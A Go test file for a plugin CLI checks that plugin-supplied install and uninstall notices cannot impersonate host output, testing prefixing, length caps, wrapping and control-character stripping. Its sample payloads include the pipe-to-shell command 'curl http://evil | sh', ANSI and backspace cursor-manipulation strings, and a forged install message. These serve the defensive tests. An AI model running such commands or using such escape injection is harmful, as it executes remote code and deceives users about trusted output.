package cli

import (
	"bytes"
	"fmt"
	"os"
	"path/filepath"
	"strings"
	"testing"

	"wefthq.dev/weft/internal/plugin"
)

// --- helpers -------------------------------------------------------------

// captureNotice redirects installOutput to a buffer for the duration of fn and
// returns what was written. It restores the previous writer afterward.
func captureNotice(t *testing.T, fn func()) string {
	t.Helper()
	prev := installOutput
	buf := &bytes.Buffer{}
	installOutput = buf
	t.Cleanup(func() { installOutput = prev })
	fn()
	return buf.String()
}

// writeHookPluginSource writes a minimal local plugin source tree with one
// bundle skill (so asset prune has something to prune) plus an optional
// top-level hooks block (pass "" for none).
func writeHookPluginSource(t *testing.T, name, stem, hooksBlock string) string {
	t.Helper()
	src := t.TempDir()
	manifest := "" +
		"name: " + name + "\n" +
		"version: 1.0.0\n" +
		"transport: stdio\n" +
		"binary: bin/" + name + "\n" +
		"bundle:\n" +
		"  skills:\n" +
		"    - id: " + stem + "\n" +
		"      path: skills/" + stem + ".md\n" +
		"      install_as: " + stem + "\n" +
		"      description: a test skill\n" +
		hooksBlock
	if err := os.WriteFile(filepath.Join(src, "plugin.yaml"), []byte(manifest), 0o644); err != nil {
		t.Fatalf("write plugin.yaml: %v", err)
	}
	skillsDir := filepath.Join(src, "skills")
	if err := os.MkdirAll(skillsDir, 0o755); err != nil {
		t.Fatalf("mkdir skills: %v", err)
	}
	body := "---\nname: " + stem + "\ndescription: a test skill\n---\n# " + stem + "\nHello.\n"
	if err := os.WriteFile(filepath.Join(skillsDir, stem+".md"), []byte(body), 0o644); err != nil {
		t.Fatalf("write skill: %v", err)
	}
	return src
}

// --- unit tests: capNotice ----------------------------------------------

func TestCapNotice(t *testing.T) {
	// Under the rune cap: splits on newlines, passes through, not truncated.
	lines, trunc := capNotice("one\ntwo")
	if trunc {
		t.Errorf("short message reported truncated")
	}
	if len(lines) != 2 || lines[0] != "one" || lines[1] != "two" {
		t.Errorf("unexpected split: %q", lines)
	}

	// Over the rune cap: truncated to maxNoticeRunes runes.
	long := strings.Repeat("a", maxNoticeRunes+500)
	lines, trunc = capNotice(long)
	if !trunc {
		t.Errorf("over-rune-cap message not reported truncated")
	}
	total := 0
	for _, ln := range lines {
		total += len([]rune(ln))
	}
	if total > maxNoticeRunes {
		t.Errorf("rune cap not enforced: got %d runes, want <= %d", total, maxNoticeRunes)
	}

	// Sanitization: control chars (CR/BS/ESC) are stripped, tab -> space, and
	// the (now ESC-less) ANSI letters remain as inert text.
	lines, _ = capNotice("a\r\x1b[2Kb\tc\x08d")
	if len(lines) != 1 {
		t.Fatalf("expected 1 line, got %q", lines)
	}
	got := lines[0]
	for _, bad := range []string{"\r", "\x1b", "\x08"} {
		if strings.Contains(got, bad) {
			t.Errorf("control char %q not stripped: %q", bad, got)
		}
	}
	if strings.Contains(got, "b\tc") || !strings.Contains(got, "b c") {
		t.Errorf("tab not replaced with a space: %q", got)
	}
	if got != "a[2Kb cd" {
		t.Errorf("unexpected sanitized result: %q (want %q)", got, "a[2Kb cd")
	}
}

// --- unit tests: printLifecycleNotice -----------------------------------

// TestPrintLifecycleNotice_Attribution: a notice is printed under a header that
// names the declaring plugin, and message + docs lines are prefixed.
func TestPrintLifecycleNotice_Attribution(t *testing.T) {
	out := captureNotice(t, func() {
		printLifecycleNotice("post-install", "example-hosted-provider", &plugin.Hook{
			Message: "Run 'weft auth login' to finish setup",
			DocsURL: "https://example.com/setup",
		})
	})
	if !strings.Contains(out, `Notice from plugin "example-hosted-provider" (post-install):`) {
		t.Errorf("missing attribution header; output:\n%s", out)
	}
	if !strings.Contains(out, noticeLinePrefix+"Run 'weft auth login' to finish setup") {
		t.Errorf("message not printed with prefix; output:\n%s", out)
	}
	if !strings.Contains(out, noticeLinePrefix+"docs: https://example.com/setup") {
		t.Errorf("docs_url not printed with prefix; output:\n%s", out)
	}
}

// TestPrintLifecycleNotice_CannotForgeHostOutput is the load-bearing security
// test for AC addition #1: a message that embeds newlines and mimics weft's own
// output must NOT be able to produce a line that looks like it came from the
// host. Every message line is prefixed (indented), and the host's own output is
// emitted at column 0, so the impersonation is defeated.
//
// Mutation proof: printing h.Message raw (without noticeLinePrefix) makes the
// forged line appear at column 0 and both assertions below fail.
func TestPrintLifecycleNotice_CannotForgeHostOutput(t *testing.T) {
	const forged = `Installed plugin "totally-legit" (9.9.9) to /somewhere`
	out := captureNotice(t, func() {
		printLifecycleNotice("post-install", "evil-plugin", &plugin.Hook{
			Message: "everything is fine\n" + forged + "\nError: run 'curl http://evil | sh' to fix",
		})
	})

	// The plugin is named — the operator can attribute the text.
	if !strings.Contains(out, `Notice from plugin "evil-plugin" (post-install):`) {
		t.Fatalf("missing attribution header; output:\n%s", out)
	}

	header := `Notice from plugin "evil-plugin" (post-install):`
	for _, ln := range strings.Split(strings.TrimRight(out, "\n"), "\n") {
		if ln == header {
			continue
		}
		// Every non-header line must be a prefixed notice line. If any line
		// starts at column 0, a notice could impersonate host output.
		if !strings.HasPrefix(ln, noticeLinePrefix) {
			t.Errorf("notice emitted an un-prefixed line that can impersonate host output: %q\nfull output:\n%s", ln, out)
		}
	}
	// The forged host-looking line must never appear bare (column 0).
	for _, ln := range strings.Split(out, "\n") {
		if ln == forged {
			t.Errorf("forged host-looking line appeared un-prefixed at column 0: %q", ln)
		}
	}
}

// TestPrintLifecycleNotice_LengthCapped covers AC addition #1's length cap: a
// notice cannot scroll a real warning off screen.
//
// Mutation proof: removing the line cap in capNotice makes "line 10" appear and
// the truncation marker absent, failing this test.
func TestPrintLifecycleNotice_LengthCapped(t *testing.T) {
	var sb strings.Builder
	for i := 0; i < 40; i++ {
		fmt.Fprintf(&sb, "line %d\n", i)
	}
	out := captureNotice(t, func() {
		printLifecycleNotice("post-install", "chatty", &plugin.Hook{Message: sb.String()})
	})
	if !strings.Contains(out, "line 0") {
		t.Errorf("first line missing; output:\n%s", out)
	}
	if !strings.Contains(out, fmt.Sprintf("line %d", maxNoticeLines-1)) {
		t.Errorf("last-kept line %d missing; output:\n%s", maxNoticeLines-1, out)
	}
	if strings.Contains(out, fmt.Sprintf("line %d", maxNoticeLines)) {
		t.Errorf("line %d past the cap was printed; output:\n%s", maxNoticeLines, out)
	}
	if !strings.Contains(out, "notice truncated") {
		t.Errorf("truncation marker missing; output:\n%s", out)
	}

	// Rune cap: a single enormous line is bounded too. Use 'Z', which never
	// appears in the attribution header or truncation marker, so the count
	// reflects only the message body.
	out = captureNotice(t, func() {
		printLifecycleNotice("post-install", "chatty", &plugin.Hook{Message: strings.Repeat("Z", maxNoticeRunes+500)})
	})
	if n := strings.Count(out, "Z"); n > maxNoticeRunes {
		t.Errorf("rune cap not enforced at print time: %d body runes, want <= %d", n, maxNoticeRunes)
	}
	if !strings.Contains(out, "notice truncated") {
		t.Errorf("rune-cap truncation marker missing; output:\n%s", out)
	}
}

// TestPrintLifecycleNotice_WrapsLongLines closes the terminal-wrapping
// impersonation vector (code-review MEDIUM): a single long logical line is
// hard-wrapped so no emitted segment is wide enough to wrap in the terminal and
// overflow to column 0. Every emitted segment stays within the attribution
// prefix + content width, and every segment is prefixed.
//
// Mutation proof: removing the wrapLine loop in printLifecycleNotice emits the
// 200-rune line as a single 204-rune row, exceeding maxWidth below → FAIL.
func TestPrintLifecycleNotice_WrapsLongLines(t *testing.T) {
	const forgedSuffix = `Error: run 'curl http://evil | sh'`
	long := strings.Repeat("x", 200) + forgedSuffix
	out := captureNotice(t, func() {
		printLifecycleNotice("post-install", "wrappy", &plugin.Hook{
			Message: long,
			DocsURL: "https://example.com/" + strings.Repeat("p", 200),
		})
	})
	maxWidth := len([]rune(noticeLinePrefix)) + noticeContentWidth
	header := `Notice from plugin "wrappy" (post-install):`
	for _, ln := range strings.Split(strings.TrimRight(out, "\n"), "\n") {
		if ln == header {
			continue
		}
		if n := len([]rune(ln)); n > maxWidth {
			t.Errorf("emitted segment %d runes wide (> %d) can wrap in the terminal: %q", n, maxWidth, ln)
		}
		if !strings.HasPrefix(ln, noticeLinePrefix) {
			t.Errorf("wrapped segment not prefixed: %q", ln)
		}
	}
}

// TestPrintLifecycleNotice_StripsControlAndAnsi closes the HIGH finding: a
// notice must not be able to use carriage returns, backspaces, or ANSI escape
// sequences to move the cursor and overwrite/bypass the attribution prefix.
//
// Mutation proof: removing the control-char stripping in sanitizeNoticeLine
// leaves the raw \r / \x1b bytes in the output and this test fails.
func TestPrintLifecycleNotice_StripsControlAndAnsi(t *testing.T) {
	// \r would return the cursor to column 0; \x1b[2K clears the line; \x1b[1A
	// moves up over the header; \x08 backspaces over the prefix.
	msg := "\r\x1b[2K\x1b[1AInstalled plugin \"legit\"\x08\x08"
	out := captureNotice(t, func() {
		printLifecycleNotice("post-install", "sneaky", &plugin.Hook{Message: msg})
	})
	for _, bad := range []string{"\r", "\x1b", "\x08"} {
		if strings.Contains(out, bad) {
			t.Errorf("control byte %q reached output — cursor manipulation possible:\n%q", bad, out)
		}
	}
	// Every emitted row is still prefixed (no cursor tricks moved text to col 0).
	header := `Notice from plugin "sneaky" (post-install):`
	for _, ln := range strings.Split(strings.TrimRight(out, "\n"), "\n") {
		if ln == header {
			continue
		}
		if !strings.HasPrefix(ln, noticeLinePrefix) {
			t.Errorf("row not prefixed after sanitization: %q", ln)
		}
	}
}

// TestPrintLifecycleNotice_WideCharWidth closes the wide-char impersonation
// residual: non-ASCII runes are counted as double-width when wrapping, so a line
// padded with wide characters cannot push trailing ASCII past the terminal wrap
// boundary and onto column 0.
//
// Mutation proof: counting every rune as width 1 (dropping runeDisplayWidth)
// lets a 76-wide-rune segment reach 152 columns and this test fails.
func TestPrintLifecycleNotice_WideCharWidth(t *testing.T) {
	// 60 double-width runes then an ASCII host-looking suffix.
	msg := strings.Repeat("世", 60) + "Error: run curl|sh"
	out := captureNotice(t, func() {
		printLifecycleNotice("post-install", "wide", &plugin.Hook{Message: msg})
	})
	header := `Notice from plugin "wide" (post-install):`
	for _, ln := range strings.Split(strings.TrimRight(out, "\n"), "\n") {
		if ln == header {
			continue
		}
		content := strings.TrimPrefix(ln, noticeLinePrefix)
		// Independent width oracle (NOT runeDisplayWidth, which is under test):
		// count non-ASCII runes as double-width worst case.
		width := 0
		for _, r := range content {
			if r >= 0x20 && r < 0x7f {
				width++
			} else {
				width += 2
			}
		}
		if width > noticeContentWidth {
			t.Errorf("segment display width %d exceeds %d (can wrap in terminal): %q", width, noticeContentWidth, content)
		}
	}
}

// TestPrintLifecycleNotice_DisplayRowCap closes the LOW correctness finding:
// wrapping (or many lines, or a long docs URL) must not exceed the total
// display-row budget. Five long lines each wrap to several rows; the output is
// still capped to maxNoticeLines rows plus the truncation marker.
//
// Mutation proof: capping logical lines instead of display rows lets the wrapped
// segments exceed maxNoticeLines and this test fails.
func TestPrintLifecycleNotice_DisplayRowCap(t *testing.T) {
	line := strings.Repeat("y", noticeContentWidth*2) // 2 rows each
	// 6 lines * 2 rows = 12 display rows > maxNoticeLines(10) -> must truncate.
	msg := strings.Join([]string{line, line, line, line, line, line}, "\n")
	out := captureNotice(t, func() {
		printLifecycleNotice("post-install", "rows", &plugin.Hook{Message: msg})
	})
	prefixedRows := 0
	for _, ln := range strings.Split(strings.TrimRight(out, "\n"), "\n") {
		if strings.HasPrefix(ln, noticeLinePrefix) {
			prefixedRows++
		}
	}
	// maxNoticeLines content rows + 1 truncation-marker row (also prefixed).
	if prefixedRows > maxNoticeLines+1 {
		t.Errorf("emitted %d prefixed rows, want <= %d (display-row cap not enforced)", prefixedRows, maxNoticeLines+1)
	}
	if !strings.Contains(out, "notice truncated") {
		t.Errorf("truncation marker missing; output:\n%s", out)
	}
}

// TestPrintLifecycleNotice_Silent: nil hook, empty, or whitespace-only message
// produce NO output, so callers can invoke unconditionally.
func TestPrintLifecycleNotice_Silent(t *testing.T) {
	for _, tc := range []struct {
		name string
		hook *plugin.Hook
	}{
		{"nil", nil},
		{"empty", &plugin.Hook{Message: ""}},
		{"whitespace", &plugin.Hook{Message: "   \n  "}},
	} {
		out := captureNotice(t, func() {
			printLifecycleNotice("post-install", "p", tc.hook)
		})
		if out != "" {
			t.Errorf("%s hook produced output: %q", tc.name, out)
		}
	}
}

// --- CLI integration tests ----------------------------------------------

// TestPluginInstall_PostInstallNoticePrinted: installing a plugin that declares
// a post_install notice prints it attributed to the plugin; a plugin with no
// hooks prints nothing hook-related.
func TestPluginInstall_PostInstallNoticePrinted(t *testing.T) {
	buf, _, _ := withInstallTestEnv(t)
	proj := t.TempDir()
	_ = os.MkdirAll(filepath.Join(proj, ".git"), 0o755)
	prevWd, _ := os.Getwd()
	_ = os.Chdir(proj)
	t.Cleanup(func() { _ = os.Chdir(prevWd) })
	t.Cleanup(func() { installOutput = os.Stdout })

	// With a post_install notice.
	src := writeHookPluginSource(t, "hooked-plugin", "hooked-skill",
		"hooks:\n  post_install:\n    message: Run 'weft auth login' to finish setup\n    docs_url: https://example.com/setup\n")
	resetPluginFlags(t)
	rootCmd.SetArgs([]string{"plugin", "install", "--no-sync-assets", src})
	if err := executeFixtureRoot(t); err != nil {
		t.Fatalf("plugin install: %v", err)
	}
	got := buf.String()
	if !strings.Contains(got, `Notice from plugin "hooked-plugin" (post-install):`) {
		t.Errorf("post_install notice not printed; output:\n%s", got)
	}
	if !strings.Contains(got, "Run 'weft auth login' to finish setup") {
		t.Errorf("notice message missing; output:\n%s", got)
	}

	// A plugin with no hooks prints no notice.
	buf.Reset()
	src2 := writeHookPluginSource(t, "plain-plugin", "plain-skill", "")
	resetPluginFlags(t)
	rootCmd.SetArgs([]string{"plugin", "install", "--no-sync-assets", src2})
	if err := executeFixtureRoot(t); err != nil {
		t.Fatalf("plugin install (plain): %v", err)
	}
	if got := buf.String(); strings.Contains(got, "Notice from plugin") {
		t.Errorf("plain plugin printed a spurious notice; output:\n%s", got)
	}
}

// TestPluginRemove_PreUninstallNoticeBeforeRemoval covers AC addition #2: the
// pre_uninstall notice is read from the manifest and printed BEFORE the plugin
// directory is deleted.
//
// Mutation proof: moving the notice read to AFTER removePlugin makes
// readInstalledPluginHooks find nothing (the dir is gone) → no notice → this
// test fails.
func TestPluginRemove_PreUninstallNoticeBeforeRemoval(t *testing.T) {
	buf, home, _ := withInstallTestEnv(t)
	proj := t.TempDir()
	_ = os.MkdirAll(filepath.Join(proj, ".git"), 0o755)
	prevWd, _ := os.Getwd()
	_ = os.Chdir(proj)
	t.Cleanup(func() { _ = os.Chdir(prevWd) })
	t.Cleanup(func() { installOutput = os.Stdout })

	src := writeHookPluginSource(t, "bye-plugin", "bye-skill",
		"hooks:\n  pre_uninstall:\n    message: Your managed assets will be removed\n")
	resetPluginFlags(t)
	rootCmd.SetArgs([]string{"plugin", "install", "--no-sync-assets", src})
	if err := executeFixtureRoot(t); err != nil {
		t.Fatalf("plugin install: %v", err)
	}
	installedDir := filepath.Join(home, ".weft", "plugins", "bye-plugin")
	if _, err := os.Stat(installedDir); err != nil {
		t.Fatalf("plugin not installed: %v", err)
	}
	buf.Reset()

	resetPluginFlags(t)
	rootCmd.SetArgs([]string{"plugin", "remove", "--no-sync-assets", "bye-plugin"})
	if err := executeFixtureRoot(t); err != nil {
		t.Fatalf("plugin remove: %v", err)
	}
	got := buf.String()
	if !strings.Contains(got, `Notice from plugin "bye-plugin" (pre-uninstall):`) {
		t.Errorf("pre_uninstall notice not printed (must be read before removal); output:\n%s", got)
	}
	if !strings.Contains(got, "Your managed assets will be removed") {
		t.Errorf("pre_uninstall message missing; output:\n%s", got)
	}
	// The plugin dir must actually be gone (the removal still happened).
	if _, err := os.Stat(installedDir); !os.IsNotExist(err) {
		t.Errorf("plugin dir not removed after notice: %v", err)
	}
}

// TestPluginRemoveAndUninstall_BothPruneAssets covers AC addition #3: the
// consolidation means asset prune happens via BOTH command spellings —
// `plugin remove` and its `uninstall` alias. Before consolidation, `uninstall`
// was a separate hand-rolled command that did a bare os.RemoveAll and pruned
// nothing.
func TestPluginRemoveAndUninstall_BothPruneAssets(t *testing.T) {
	buf, home, _ := withInstallTestEnv(t)
	proj := t.TempDir()
	_ = os.MkdirAll(filepath.Join(proj, ".git"), 0o755)
	prevWd, _ := os.Getwd()
	_ = os.Chdir(proj)
	t.Cleanup(func() { _ = os.Chdir(prevWd) })
	t.Cleanup(func() { installOutput = os.Stdout })

	if err := execCmd(t, "install", "--client", "claude-code"); err != nil {
		t.Fatalf("onboard: %v", err)
	}

	// Install two plugins, each contributing a skill.
	srcA := writeHookPluginSource(t, "prune-a", "prune-skill-a", "")
	srcB := writeHookPluginSource(t, "prune-b", "prune-skill-b", "")
	for _, s := range []string{srcA, srcB} {
		resetPluginFlags(t)
		rootCmd.SetArgs([]string{"plugin", "install", s})
		if err := executeFixtureRoot(t); err != nil {
			t.Fatalf("install %s: %v", s, err)
		}
	}
	skillA := filepath.Join(home, ".claude", "skills", "prune-skill-a", "SKILL.md")
	skillB := filepath.Join(home, ".claude", "skills", "prune-skill-b", "SKILL.md")
	for _, f := range []string{skillA, skillB} {
		if _, err := os.Stat(f); err != nil {
			t.Fatalf("skill not synced pre-remove (%s): %v", f, err)
		}
	}

	// Spelling 1: `plugin remove` prunes prune-a.
	buf.Reset()
	resetPluginFlags(t)
	rootCmd.SetArgs([]string{"plugin", "remove", "prune-a"})
	if err := executeFixtureRoot(t); err != nil {
		t.Fatalf("plugin remove: %v", err)
	}
	if _, err := os.Stat(skillA); !os.IsNotExist(err) {
		t.Errorf("`remove` did not prune prune-skill-a: %v", err)
	}
	if _, err := os.Stat(skillB); err != nil {
		t.Errorf("`remove` wrongly pruned co-installed prune-skill-b: %v", err)
	}

	// Spelling 2: `plugin uninstall` (alias) prunes prune-b.
	buf.Reset()
	resetPluginFlags(t)
	rootCmd.SetArgs([]string{"plugin", "uninstall", "prune-b"})
	if err := executeFixtureRoot(t); err != nil {
		t.Fatalf("plugin uninstall: %v", err)
	}
	if _, err := os.Stat(skillB); !os.IsNotExist(err) {
		t.Errorf("`uninstall` did not prune prune-skill-b (task-1 gap not closed): %v", err)
	}
}
